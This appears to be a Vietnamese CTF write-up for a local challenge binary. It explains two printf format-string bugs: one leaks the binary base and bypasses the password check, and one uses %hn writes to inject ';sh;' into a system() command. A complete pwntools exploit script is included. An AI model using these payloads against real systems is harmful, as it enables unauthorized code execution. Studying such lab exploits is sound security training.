# Phân tích code

## main
<img width="756" height="446" alt="image" src="https://github.com/user-attachments/assets/25b51552-293d-42ed-8077-3c74183dc8f3" />

Chương trình cho phép nhập vào biến name và passwd. Sau đó passwd được so sánh với backup_passwd, nếu đúng thì nhảy vào `write_passwd`.

- Có lỗ hổng *format string* ở lệnh `printf` nhận tham số đầu là name.

## Mitigation

<img width="770" height="276" alt="image" src="https://github.com/user-attachments/assets/4436d439-f2e8-4c35-adf8-e593e72543a4" />

## Khai thác

Xem gdb tại lệnh`printf` để xem các dữ liệu khai thác được:

<img width="1172" height="617" alt="image" src="https://github.com/user-attachments/assets/222d10ee-ec45-4986-80e0-88a7ba9c1e38" />

Trong Stack có biến secret chứa địa chỉ backup_passwd.

- Leak binary: '%7$p' để in ra địa chỉ 
- Bypass kiểm tra passwd: '%7$n' ghi đè NULL BYTE vào backup_passwd. Khi chương trình gọi `strncmp` thì so sánh 0 BYTE (passwd nhập gì cũng pass).

Format string lần 1 :

    payload=f'%7$n%7$p'.encode()
    p.sendafter(b'Account:',payload)
    p.recvuntil(b'Account: ')
    exe_leak=int(p.recvline(),16)
    exe.address=exe_leak-exe.sym['backup_passwd']
    print(hex(exe_leak))

Sau khi đã kiểm tra passwd thì chương trình sẽ nhảy vào hàm `write_passwd`.

## write_passwd
<img width="777" height="432" alt="image" src="https://github.com/user-attachments/assets/8ad2469c-c2e4-4a4a-9292-81d445da9ad0" />

- Có lỗ hổng *format string* ở lệnh `printf` nhận tham số đầu là passwd.

- Bên cạnh đó còn có lệnh đưa chuỗi kí tự trong backup_passwd vào câu lệnh trong cmd. Sau đó `system` thực thi câu lệnh trong cmd. Có thể ngắt lệnh echo để gọi lệnh tiếp theo tạo shell.

Nhập *format string* để ghi đè backup_passwd `";sh;"aa` thì ta sẽ được chuỗi trong cmd như sau:

    echo "";sh;"aa" > admin

    lệnh 1: echo ""
    lệnh 2: sh        //tạo shell
    lệnh 3: "aa" > admin

Format string lần 2 :

    backup_passwd=exe.sym['backup_passwd']
    sh=u64(b'";sh;"aa')

    data={            
        (bin>>0)&0xffff:backup_passwd,
        (bin>>16)&0xffff:backup_passwd+2,
        (bin>>32)&0xffff:backup_passwd+4,
        (bin>>48)&0xffff:backup_passwd+6,
    }    
    order=sorted(data)
    
    payload=f'%{order[0]}c%42$hn'.encode()
    payload+=f'%{order[1]-order[0]}c%43$hn'.encode()
    payload+=f'%{order[2]-order[1]}c%44$hn'.encode()
    payload+=f'%{order[3]-order[2]}c%45$hn'.encode()
    payload=payload.ljust(64,b'A')
    payload+=p64(data[order[0]])
    payload+=p64(data[order[1]])
    payload+=p64(data[order[2]])
    payload+=p64(data[order[3]])
    
    p.sendlineafter(b'Password:',payload)

# Script python

    #!/usr/bin/env python3
    from pwn import *
    exe = ELF("./001_patched",checksec=False)
    libc_elf = ELF("./libc.so.6",checksec=False)
    ld = ELF("./ld-linux-x86-64.so.2",checksec=False)
    context.binary = exe
    p=process(exe.path)
    
    
    payload=f'%7$n%7$p'.encode()
    p.sendafter(b'Account:',payload)
    p.recvuntil(b'Account: ')
    exe_leak=int(p.recvline(),16)
    exe.address=exe_leak-exe.sym['backup_passwd']
    
    backup_passwd=exe.sym['backup_passwd']
    sh=u64(b'";sh;"aa')
    
    data={
        (sh>>0)&0xffff:backup_passwd,
        (sh>>16)&0xffff:backup_passwd+2,
        (sh>>32)&0xffff:backup_passwd+4,
        (sh>>48)&0xffff:backup_passwd+6,
    }
    order=sorted(data)
    payload=f'%{order[0]}c%42$hn'.encode()
    payload+=f'%{order[1]-order[0]}c%43$hn'.encode()
    payload+=f'%{order[2]-order[1]}c%44$hn'.encode()
    payload+=f'%{order[3]-order[2]}c%45$hn'.encode()
    payload=payload.ljust(64,b'A')
    payload+=p64(data[order[0]])
    payload+=p64(data[order[1]])
    payload+=p64(data[order[2]])
    payload+=p64(data[order[3]])
    p.sendlineafter(b'Password:',payload)
    
    p.sendlineafter(b'Password:',payload)
    
    p.interactive()
